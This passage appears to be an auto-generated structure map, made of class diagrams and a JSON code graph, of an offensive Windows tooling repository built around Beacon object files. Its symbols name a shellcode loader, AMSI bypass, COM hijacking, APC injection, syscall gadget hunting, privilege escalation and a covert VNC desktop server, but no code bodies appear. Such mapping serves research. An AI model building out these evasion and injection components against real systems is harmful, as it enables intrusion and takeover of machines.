    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +find_syscall_gadget(HMODULE mod)
  }
  class shellcodeloader_c__OBJECT_ATTRIBUTES {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +find_syscall_gadget(HMODULE mod)
  }
  class shellcodeloader_c__PEB_LDR_DATA {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +find_syscall_gadget(HMODULE mod)
  }
  class shellcodeloader_c__LDR_MODULE {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +find_syscall_gadget(HMODULE mod)
  }
  class shellcodeloader_c__PEB {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +find_syscall_gadget(HMODULE mod)
  }
  class shellcodeloader_c_DATA {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +find_syscall_gadget(HMODULE mod)
  }
```

#### `sudo.c`

```mermaid
classDiagram
  direction LR
  class sudo_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +args_request_revert(const char* args, int alen)
    +go(char *args, int alen)
  }
```

---

## Code Property Graph

Machine-readable Code Property Graph (CPG) in JSON-LD format. This block allows AI agents to parse the full structural graph without additional file reads. Compatible with GraphRAG pipelines.

```json
{"@context": "https://schema.org", "analysis": {"communities": [{"cohesion": 1.0, "id": 0, "label": "root", "size": 7}], "god_nodes": [{"node_id": "beacon.h", "score": 12.4}, {"node_id": "loader_fluc.c", "score": 10.5}, {"node_id": "iat_resolve.c", "score": 8.7}, {"node_id": "loader.c", "score": 8.5}, {"node_id": "desktop_vnc.c", "score": 7.4}, {"node_id": "shellcodeloader.c", "score": 6.1}, {"node_id": "sudo.c", "score": 3.3}, {"node_id": "getsystem.c", "score": 3.0}, {"node_id": "experiments/loader2.c", "score": 1.7}, {"node_id": "build.sh", "score": 0.0}], "surprising_connections": []}, "edges": [{"confidence": "EXTRACTED", "relation": "imports", "source": "beacon.h", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "desktop_vnc.c", "target": "winsock2.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "desktop_vnc.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "experiments/loader2.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "experiments/loader2.c", "target": "wininet.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "experiments/loader2.c", "target": "stdio.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "experiments/loader2.c", "target": "stdlib.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "experiments/loader2.c", "target": "string.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "experiments/loader2.c", "target": "process.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "experiments/loader2.c", "target": "tlhelp32.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "getsystem.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "getsystem.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "iat_resolve.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "iat_resolve.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader_fluc.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader_fluc.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "shellcodeloader.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "shellcodeloader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "sudo.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "sudo.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "getsystem.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "iat_resolve.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "loader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "loader_fluc.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "shellcodeloader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "sudo.c", "target": "beacon.h"}], "generator": "readmenator", "metadata": {"edge_count": 28, "file_count": 10, "language_count": 3, "symbol_count": 376}, "nodes": [{"id": "beacon.h", "kind": "module", "label": "beacon.h", "language": "h", "sha256": "d5a46bb7622dba61", "symbol_count": 4, "symbols": [{"kind": "struct", "line": 17, "name": "datap"}, {"kind": "macro", "line": 13, "name": "BEACON_H", "signature": "#define BEACON_H"}, {"kind": "macro", "line": 33, "name": "CALLBACK_OUTPUT", "signature": "#define CALLBACK_OUTPUT"}, {"kind": "macro", "line": 34, "name": "CALLBACK_ERROR", "signature": "#define CALLBACK_ERROR"}]}, {"id": "build.sh", "kind": "module", "label": "build.sh", "language": "sh", "sha256": "47b6c85d9381e8f2", "symbol_count": 0, "symbols": []}, {"id": "desktop_vnc.c", "kind": "module", "label": "desktop_vnc.c", "language": "c", "sha256": "117386c56856152e", "symbol_count": 74, "symbols": [{"kind": "struct", "line": 105, "name": "api_t"}, {"kind": "struct", "line": 128, "name": "vnc_ctx_t"}, {"kind": "function", "line": 145, "name": "heap_get", "signature": "static void *heap_get(SIZE_T size)"}, {"kind": "function", "line": 151, "name": "heap_drop", "signature": "static void heap_drop(void *ptr)"}, {"kind": "function", "line": 157, "name": "memzero", "signature": "static void memzero(void *dst, SIZE_T len)"}, {"kind": "function", "line": 164, "name": "close_handle", "signature": "static void close_handle(HANDLE handle)"}, {"kind": "function", "line": 170, "name": "rows_differ", "signature": "static int rows_differ(const unsigned short *a, const unsigned short *b, int words)"}, {"kind": "function", "line": 180, "name": "load_module", "signature": "static void *load_module(const char *name)"}, {"kind": "function", "line": 185, "name": "proc_addr", "signature": "static void *proc_addr(void *module, const char *name)"}, {"kind": "function", "line": 192, "name": "fill_api", "signature": "static void fill_api(api_t *api)"}, {"kind": "function", "line": 219, "name": "b64_encode", "signature": "static void b64_encode(const unsigned char *src, int len, char *dst, int *out_len)"}, {"kind": "function", "line": 250, "name": "emit_b64", "signature": "static void emit_b64(const unsigned char *data, int len, const char *header)"}, {"kind": "function", "line": 281, "name": "rle_gray", "signature": "static int rle_gray(unsigned char *dst, int dst_max, const unsigned char *gray, int count)"}, {"kind": "function", "line": 298, "name": "append_str", "signature": "static void append_str(char **cursor, const char *text)"}, {"kind": "function", "line": 304, "name": "append_int", "signature": "static void append_int(char **cursor, int value)"}, {"kind": "function", "line": 322, "name": "parse_tokens", "signature": "static void parse_tokens(const char *args, char tokens[8][32], int *token_count)"}, {"kind": "function", "line": 341, "name": "token_int", "signature": "static int token_int(const char *token, int fallback)"}, {"kind": "function", "line": 358, "name": "go_snap", "signature": "static void go_snap(const char *args)"}, {"kind": "function", "line": 506, "name": "rgb565_capture", "signature": "static void rgb565_capture(vnc_ctx_t *ctx)"}, {"kind": "function", "line": 563, "name": "sock_send_all", "signature": "static int sock_send_all(SOCKET sock, const char *data, int len)"}, {"kind": "function", "line": 576, "name": "sock_recv_fill", "signature": "static int sock_recv_fill(SOCKET sock, char *buffer, int len)"}, {"kind": "function", "line": 589, "name": "put_u16", "signature": "static void put_u16(char *dst, int value)"}, {"kind": "function", "line": 595, "name": "put_u32", "signature": "static void put_u32(char *dst, int value)"}, {"kind": "function", "line": 603, "name": "bitrev8", "signature": "static unsigned char bitrev8(unsigned char b)"}, {"kind": "function", "line": 611, "name": "make_event_name", "signature": "static void make_event_name(char *out, int cap)"}, {"kind": "function", "line": 626, "name": "vnc_des_encrypt", "signature": "static int vnc_des_encrypt(const char *password, const unsigned char challenge[16], unsigned char..."}, {"kind": "function", "line": 672, "name": "random_challenge", "signature": "static void random_challenge(unsigned char out[16])"}, {"kind": "function", "line": 687, "name": "gen_password", "signature": "static void gen_password(char out[9])"}, {"kind": "function", "line": 700, "name": "rfb_handshake", "signature": "static int rfb_handshake(SOCKET client, vnc_ctx_t *ctx)"}, {"kind": "function", "line": 775, "name": "send_framebuffer_update", "signature": "static void send_framebuffer_update(SOCKET client, vnc_ctx_t *ctx, int incremental)"}, {"kind": "function", "line": 838, "name": "rfb_pointer_event", "signature": "static void rfb_pointer_event(vnc_ctx_t *ctx, const char *msg, unsigned char *prev_mask)"}, {"kind": "function", "line": 868, "name": "rfb_key_event", "signature": "static void rfb_key_event(vnc_ctx_t *ctx, const char *msg)"}, {"kind": "function", "line": 967, "name": "serve_client", "signature": "static void serve_client(SOCKET client, vnc_ctx_t *ctx)"}, {"kind": "function", "line": 1060, "name": "vnc_server_thread", "signature": "static DWORD WINAPI vnc_server_thread(void *arg)"}, {"kind": "function", "line": 1107, "name": "go_serve", "signature": "static void go_serve(const char *args)"}, {"kind": "function", "line": 1252, "name": "go_stop", "signature": "static void go_stop(void)"}, {"kind": "function", "line": 1275, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 13, "name": "desktop", "signature": "* watch the live desktop (MITRE T1021.005). * mode = view (default) or full (mouse + keyboard * injection, a documented lab capability). * stop signal the serve thread (named event) to exit. * * Every"}, {"kind": "function", "line": 45, "name": "BeaconPrintf", "signature": "extern void BeaconPrintf(int type, const char *fmt, ...);"}, {"kind": "function", "line": 46, "name": "BofPinSections", "signature": "extern void BofPinSections(void);"}, {"kind": "function", "line": 79, "name": "short", "signature": "typedef unsigned short (WINAPI *htons_t)(unsigned short);"}, {"kind": "function", "line": 80, "name": "long", "signature": "typedef unsigned long (WINAPI *htonl_t)(unsigned long);"}, {"kind": "function", "line": 675, "name": "char", "signature": "typedef unsigned char (WINAPI *pSystemFunction036)(void *, unsigned long);"}, {"kind": "variable", "line": 48, "name": "__imp_WSAStartup", "signature": "extern void *__imp_WSAStartup;"}, {"kind": "variable", "line": 49, "name": "__imp_WSASocketA", "signature": "extern void *__imp_WSASocketA;"}, {"kind": "variable", "line": 50, "name": "__imp_bind", "signature": "extern void *__imp_bind;"}, {"kind": "variable", "line": 51, "name": "__imp_listen", "signature": "extern void *__imp_listen;"}, {"kind": "variable", "line": 52, "name": "__imp_accept", "signature": "extern void *__imp_accept;"}, {"kind": "variable", "line": 53, "name": "__imp_send", "signature": "extern void *__imp_send;"}, {"kind": "variable", "line": 54, "name": "__imp_recv", "signature": "extern void *__imp_recv;"}, {"kind": "variable", "line": 55, "name": "__imp_closesocket", "signature": "extern void *__imp_closesocket;"}, {"kind": "variable", "line": 56, "name": "__imp_htons", "signature": "extern void *__imp_htons;"}, {"kind": "variable", "line": 57, "name": "__imp_htonl", "signature": "extern void *__imp_htonl;"}, {"kind": "variable", "line": 58, "name": "__imp_select", "signature": "extern void *__imp_select;"}, {"kind": "variable", "line": 59, "name": "__imp_ioctlsocket", "signature": "extern void *__imp_ioctlsocket;"}, {"kind": "variable", "line": 60, "name": "__imp_LoadLibraryA", "signature": "extern void *__imp_LoadLibraryA;"}, {"kind": "variable", "line": 61, "name": "__imp_GetModuleHandleA", "signature": "extern void *__imp_GetModuleHandleA;"}, {"kind": "variable", "line": 62, "name": "__imp_GetProcAddress", "signature": "extern void *__imp_GetProcAddress;"}, {"kind": "variable", "line": 63, "name": "__imp_VirtualAlloc", "signature": "extern void *__imp_VirtualAlloc;"}, {"kind": "variable", "line": 64, "name": "__imp_VirtualFree", "signature": "extern void *__imp_VirtualFree;"}, {"kind": "variable", "line": 65, "name": "__imp_CreateThread", "signature": "extern void *__imp_CreateThread;"}, {"kind": "variable", "line": 66, "name": "__imp_Sleep", "signature": "extern void *__imp_Sleep;"}, {"kind": "variable", "line": 67, "name": "__imp_CloseHandle", "signature": "extern void *__imp_CloseHandle;"}, {"kind": "variable", "line": 68, "name": "__imp_GetTickCount64", "signature": "extern void *__imp_GetTickCount64;"}, {"kind": "variable", "line": 69, "name": "__imp_GetCurrentProcessId", "signature": "extern void *__imp_GetCurrentProcessId;"}, {"kind": "macro", "line": 30, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 34, "name": "CALLBACK_OUTPUT", "signature": "#define CALLBACK_OUTPUT"}, {"kind": "macro", "line": 35, "name": "CALLBACK_ERROR", "signature": "#define CALLBACK_ERROR"}, {"kind": "macro", "line": 37, "name": "DVNC_MAX_B64", "signature": "#define DVNC_MAX_B64"}, {"kind": "macro", "line": 38, "name": "DVNC_CHUNK", "signature": "#define DVNC_CHUNK"}, {"kind": "macro", "line": 39, "name": "DVNC_DEFAULT_PORT", "signature": "#define DVNC_DEFAULT_PORT"}, {"kind": "macro", "line": 40, "name": "DVNC_DEFAULT_SCALE", "signature": "#define DVNC_DEFAULT_SCALE"}, {"kind": "macro", "line": 41, "name": "DVNC_POLL_MS", "signature": "#define DVNC_POLL_MS"}, {"kind": "macro", "line": 42, "name": "FIONBIO_IOCTL", "signature": "#define FIONBIO_IOCTL"}]}, {"id": "experiments/loader2.c", "kind": "module", "label": "loader2.c", "language": "c", "sha256": "cc2153a1b1908d4f", "symbol_count": 17, "symbols": [{"doc": "=============== SAFE MEMORY VALIDATION ===============", "kind": "function", "line": 105, "name": "IsMemoryReadableSafe", "signature": "static BOOLEAN IsMemoryReadableSafe(LPVOID ptr, SIZE_T size)"}, {"doc": "=============== CORRECTED APC-BASED INJECTION (NOT TRULY THREADLESS) ===============", "kind": "function", "line": 140, "name": "CorrectedAPCBasedInjection", "signature": "static BOOLEAN CorrectedAPCBasedInjection(DWORD target_pid, LPVOID shellcode, SIZE_T shellcode_size)"}, {"doc": "=============== FUNCTIONAL COM HIJACKING WITH TRIGGER ===============", "kind": "function", "line": 238, "name": "FunctionalCOMHijack", "signature": "static BOOLEAN FunctionalCOMHijack()"}, {"doc": "=============== ENHANCED VEH HANDLER WITH ANTI-DEBUGGING ===============", "kind": "function", "line": 331, "name": "EnhancedVectoredExceptionHandler", "signature": "static LONG WINAPI EnhancedVectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)"}, {"doc": "=============== ENHANCED AMSI BYPASS ===============", "kind": "function", "line": 391, "name": "EnhancedAMSIBypass", "signature": "static BOOLEAN EnhancedAMSIBypass()"}, {"doc": "=============== ENHANCED MEMORY FLUCTUATION ===============", "kind": "function", "line": 433, "name": "EnhancedMemoryFluctuationWithAdvancedVEH", "signature": "static BOOLEAN EnhancedMemoryFluctuationWithAdvancedVEH()"}, {"doc": "=============== MAIN APPLICATION - FULLY CORRECTED ===============", "kind": "function", "line": 489, "name": "main", "signature": "int main(int argc, char* argv[])"}, {"kind": "macro", "line": 37, "name": "APC_TARGET_DLL", "signature": "#define APC_TARGET_DLL"}, {"kind": "macro", "line": 38, "name": "REMOTE_THREADLESS_PORT", "signature": "#define REMOTE_THREADLESS_PORT"}, {"kind": "macro", "line": 39, "name": "TRIGGER_FILE", "signature": "#define TRIGGER_FILE"}, {"kind": "macro", "line": 42, "name": "MALICIOUS_CLSID", "signature": "#define MALICIOUS_CLSID"}, {"kind": "macro", "line": 43, "name": "MALICIOUS_INTERFACE_IID", "signature": "#define MALICIOUS_INTERFACE_IID"}, {"kind": "macro", "line": 44, "name": "REGISTRY_KEY_SOFTWARE_CLASSES", "signature": "#define REGISTRY_KEY_SOFTWARE_CLASSES"}, {"kind": "macro", "line": 45, "name": "TRIGGER_CLASS", "signature": "#define TRIGGER_CLASS"}, {"kind": "macro", "line": 48, "name": "VEH_EXCEPTION_CODE", "signature": "#define VEH_EXCEPTION_CODE"}, {"kind": "macro", "line": 49, "name": "VEH_NONCONTINUABLE", "signature": "#define VEH_NONCONTINUABLE"}, {"kind": "macro", "line": 50, "name": "VEH_SINGLE_STEP", "signature": "#define VEH_SINGLE_STEP"}]}, {"id": "getsystem.c", "kind": "module", "label": "getsystem.c", "language": "c", "sha256": "3a9d35022b3e54aa", "symbol_count": 10, "symbols": [{"kind": "struct", "line": 27, "name": "tagPROCESSENTRY32"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 26, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"kind": "function", "line": 40, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 53, "name": "enable_debug_privilege", "signature": "static BOOL enable_debug_privilege(HMODULE hAdvapi32, HMODULE hKernel32,\n                        ..."}, {"kind": "function", "line": 88, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "Solo símbolos que SÍ están en g_symbol_table estándar", "kind": "variable", "line": 21, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 22, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 23, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "macro", "line": 16, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 25, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}]}, {"id": "iat_resolve.c", "kind": "module", "label": "iat_resolve.c", "language": "c", "sha256": "95e19e08baaaab68", "symbol_count": 67, "symbols": [{"kind": "struct", "line": 67, "name": "exports_t"}, {"kind": "struct", "line": 81, "name": "resolve_state_t"}, {"kind": "function", "line": 90, "name": "fold_eq", "signature": "static int fold_eq(const char *a, const char *b)"}, {"kind": "function", "line": 102, "name": "all_digits", "signature": "static int all_digits(const char *s)"}, {"kind": "function", "line": 114, "name": "parse_u64", "signature": "static unsigned long long parse_u64(const char *s)"}, {"kind": "function", "line": 124, "name": "parse_hex", "signature": "static unsigned long long parse_hex(const char *s)"}, {"kind": "function", "line": 145, "name": "diag_name", "signature": "static const char *diag_name(int code)"}, {"kind": "function", "line": 166, "name": "starts_with_ci", "signature": "static int starts_with_ci(const char *s, const char *prefix)"}, {"kind": "function", "line": 181, "name": "validated_nt", "signature": "static unsigned long long validated_nt(unsigned long long mod)"}, {"kind": "function", "line": 198, "name": "load_exports", "signature": "static int load_exports(unsigned long long mod, exports_t *e, int *diag)"}, {"kind": "function", "line": 236, "name": "lookup_name_rva", "signature": "static unsigned int lookup_name_rva(const exports_t *e, const char *name)"}, {"kind": "function", "line": 250, "name": "lookup_ordinal_rva", "signature": "static unsigned int lookup_ordinal_rva(const exports_t *e, unsigned int ord)"}, {"kind": "function", "line": 260, "name": "is_forwarder", "signature": "static int is_forwarder(const exports_t *e, unsigned int rva)"}, {"kind": "function", "line": 266, "name": "split_forwarder", "signature": "static int split_forwarder(const char *src, unsigned int maxlen,\n                           char ..."}, {"kind": "function", "line": 294, "name": "resolve_api_set", "signature": "static unsigned long long resolve_api_set(const char *target, int depth, int *diag,\n             ..."}, {"kind": "function", "line": 337, "name": "resolve_rva", "signature": "static unsigned long long resolve_rva(const exports_t *e, unsigned long long mod,\n               ..."}, {"kind": "function", "line": 419, "name": "resolve_export", "signature": "static unsigned long long resolve_export(unsigned long long mod, const char *name,\n              ..."}, {"kind": "function", "line": 435, "name": "module_export_name", "signature": "static int module_export_name(unsigned long long base, char *out, int cap)"}, {"kind": "function", "line": 457, "name": "copy_label", "signature": "static void copy_label(char *dst, int cap, const char *src)"}, {"kind": "function", "line": 469, "name": "find_kernel32_base", "signature": "static unsigned long long find_kernel32_base(unsigned long long host, int *diag,\n                ..."}, {"kind": "function", "line": 560, "name": "print_diag", "signature": "static void print_diag(unsigned long long mod, const char *modname)"}, {"kind": "function", "line": 583, "name": "parse_tokens", "signature": "static int parse_tokens(const char *args, int alen,\n                        char tokens[MAX_TOKEN..."}, {"kind": "function", "line": 613, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 62, "name": "long", "signature": "typedef unsigned long long (*gen_fn8)(unsigned long long, unsigned long long, unsigned long long, unsigned long long, unsigned long long, unsigned long long, unsigned long long, unsigned long long);"}, {"kind": "function", "line": 87, "name": "HMODULE", "signature": "static HMODULE (*g_getmodulehandle)(LPCSTR);"}, {"kind": "variable", "line": 16, "name": "__imp_GetModuleHandleA", "signature": "extern PVOID __imp_GetModuleHandleA;"}, {"kind": "variable", "line": 17, "name": "__imp_VirtualQuery", "signature": "extern PVOID __imp_VirtualQuery;"}, {"kind": "macro", "line": 12, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 19, "name": "DOS_ELFANEW", "signature": "#define DOS_ELFANEW"}, {"kind": "macro", "line": 20, "name": "NT_OPT_MAGIC", "signature": "#define NT_OPT_MAGIC"}, {"kind": "macro", "line": 21, "name": "NT_SIZE_OF_IMAGE", "signature": "#define NT_SIZE_OF_IMAGE"}, {"kind": "macro", "line": 22, "name": "NT_EXPORT_DD", "signature": "#define NT_EXPORT_DD"}, {"kind": "macro", "line": 23, "name": "NT_IMPORT_DD", "signature": "#define NT_IMPORT_DD"}, {"kind": "macro", "line": 24, "name": "IID_NAME", "signature": "#define IID_NAME"}, {"kind": "macro", "line": 25, "name": "IID_FIRSTTHUNK", "signature": "#define IID_FIRSTTHUNK"}, {"kind": "macro", "line": 26, "name": "IID_SIZE", "signature": "#define IID_SIZE"}, {"kind": "macro", "line": 27, "name": "IED_NAME", "signature": "#define IED_NAME"}, {"kind": "macro", "line": 28, "name": "IED_BASE", "signature": "#define IED_BASE"}, {"kind": "macro", "line": 29, "name": "IED_NUMFUNCS", "signature": "#define IED_NUMFUNCS"}, {"kind": "macro", "line": 30, "name": "IED_NUMNAMES", "signature": "#define IED_NUMNAMES"}, {"kind": "macro", "line": 31, "name": "IED_ADDROFFUNCS", "signature": "#define IED_ADDROFFUNCS"}, {"kind": "macro", "line": 32, "name": "IED_ADDRNAMES", "signature": "#define IED_ADDRNAMES"}, {"kind": "macro", "line": 33, "name": "IED_ADDRORDINALS", "signature": "#define IED_ADDRORDINALS"}, {"kind": "macro", "line": 35, "name": "PE_SIGNATURE", "signature": "#define PE_SIGNATURE"}, {"kind": "macro", "line": 36, "name": "PE32PLUS_MAGIC", "signature": "#define PE32PLUS_MAGIC"}, {"kind": "macro", "line": 38, "name": "MAX_THUNKS", "signature": "#define MAX_THUNKS"}, {"kind": "macro", "line": 39, "name": "MAX_DESCRIPTORS", "signature": "#define MAX_DESCRIPTORS"}, {"kind": "macro", "line": 40, "name": "MAX_FORWARD_DEPTH", "signature": "#define MAX_FORWARD_DEPTH"}, {"kind": "macro", "line": 41, "name": "MAX_TOKENS", "signature": "#define MAX_TOKENS"}, {"kind": "macro", "line": 42, "name": "MAX_TOKEN_LEN", "signature": "#define MAX_TOKEN_LEN"}, {"kind": "macro", "line": 43, "name": "MAX_ARGS", "signature": "#define MAX_ARGS"}, {"kind": "macro", "line": 44, "name": "MAX_MODULE_LEN", "signature": "#define MAX_MODULE_LEN"}, {"kind": "macro", "line": 45, "name": "MAX_FWD_STRING", "signature": "#define MAX_FWD_STRING"}, {"kind": "macro", "line": 47, "name": "DIAG_NO_HOST", "signature": "#define DIAG_NO_HOST"}, {"kind": "macro", "line": 48, "name": "DIAG_NO_IMPORT_DIR", "signature": "#define DIAG_NO_IMPORT_DIR"}, {"kind": "macro", "line": 49, "name": "DIAG_NO_KERNEL32_DESC", "signature": "#define DIAG_NO_KERNEL32_DESC"}, {"kind": "macro", "line": 50, "name": "DIAG_NO_IAT", "signature": "#define DIAG_NO_IAT"}, {"kind": "macro", "line": 51, "name": "DIAG_IAT_EXHAUSTED", "signature": "#define DIAG_IAT_EXHAUSTED"}, {"kind": "macro", "line": 52, "name": "DIAG_EXPORT_NOT_FOUND", "signature": "#define DIAG_EXPORT_NOT_FOUND"}, {"kind": "macro", "line": 53, "name": "DIAG_NO_EXPORT_DIR", "signature": "#define DIAG_NO_EXPORT_DIR"}, {"kind": "macro", "line": 54, "name": "DIAG_NO_NAMES", "signature": "#define DIAG_NO_NAMES"}, {"kind": "macro", "line": 55, "name": "DIAG_FORWARD_MODULE", "signature": "#define DIAG_FORWARD_MODULE"}, {"kind": "macro", "line": 56, "name": "DIAG_FORWARD_BAD", "signature": "#define DIAG_FORWARD_BAD"}, {"kind": "macro", "line": 57, "name": "DIAG_FORWARD_DEPTH", "signature": "#define DIAG_FORWARD_DEPTH"}, {"kind": "macro", "line": 58, "name": "DIAG_BAD_MODULE", "signature": "#define DIAG_BAD_MODULE"}, {"kind": "macro", "line": 59, "name": "DIAG_NO_VQUERY", "signature": "#define DIAG_NO_VQUERY"}, {"kind": "macro", "line": 60, "name": "DIAG_FORWARD_CYCLE", "signature": "#define DIAG_FORWARD_CYCLE"}]}, {"id": "loader.c", "kind": "module", "label": "loader.c", "language": "c", "sha256": "bd5009375a542b3c", "symbol_count": 65, "symbols": [{"kind": "struct", "line": 32, "name": "_BASE_RELOCATION_ENTRY"}, {"kind": "struct", "line": 44, "name": "_MODULEINFO"}, {"doc": "================================ TIPOS MANUALES ================================", "kind": "struct", "line": 27, "name": "DATA"}, {"kind": "type_alias", "line": 31, "name": "12", "signature": "typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;"}, {"kind": "type_alias", "line": 36, "name": "NTSTATUS", "signature": "typedef LONG NTSTATUS;"}, {"doc": "define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)", "kind": "type_alias", "line": 43, "name": "lpBaseOfDll", "signature": "typedef struct _MODULEINFO { LPVOID lpBaseOfDll;"}, {"kind": "type_alias", "line": 49, "name": "HCRYPTPROV", "signature": "typedef ULONG_PTR HCRYPTPROV;"}, {"kind": "type_alias", "line": 51, "name": "HCRYPTHASH", "signature": "typedef ULONG_PTR HCRYPTHASH;"}, {"kind": "type_alias", "line": 52, "name": "HCRYPTKEY", "signature": "typedef ULONG_PTR HCRYPTKEY;"}, {"kind": "type_alias", "line": 53, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 54, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 55, "name": "INTERNET_PORT", "signature": "typedef WORD INTERNET_PORT;"}, {"doc": "================================ FUNCIONES AUXILIARES ================================", "kind": "function", "line": 99, "name": "my_stricmp", "signature": "static int my_stricmp(const char *s1, const char *s2)"}, {"kind": "function", "line": 112, "name": "my_memcpy", "signature": "static void* my_memcpy(void* dst, const void* src, size_t len)"}, {"doc": "--- Tiny x64 code emitters for persistent stubs --------------------", "kind": "function", "line": 120, "name": "emit_mov_rax_imm64", "signature": "static unsigned char* emit_mov_rax_imm64(unsigned char* p, unsigned long long v)"}, {"kind": "function", "line": 125, "name": "emit_ret", "signature": "static unsigned char* emit_ret(unsigned char* p)"}, {"kind": "function", "line": 126, "name": "emit_mov_rcx_imm64", "signature": "static unsigned char* emit_mov_rcx_imm64(unsigned char* p, unsigned long long v)"}, {"kind": "function", "line": 131, "name": "emit_mov_rdx_imm64", 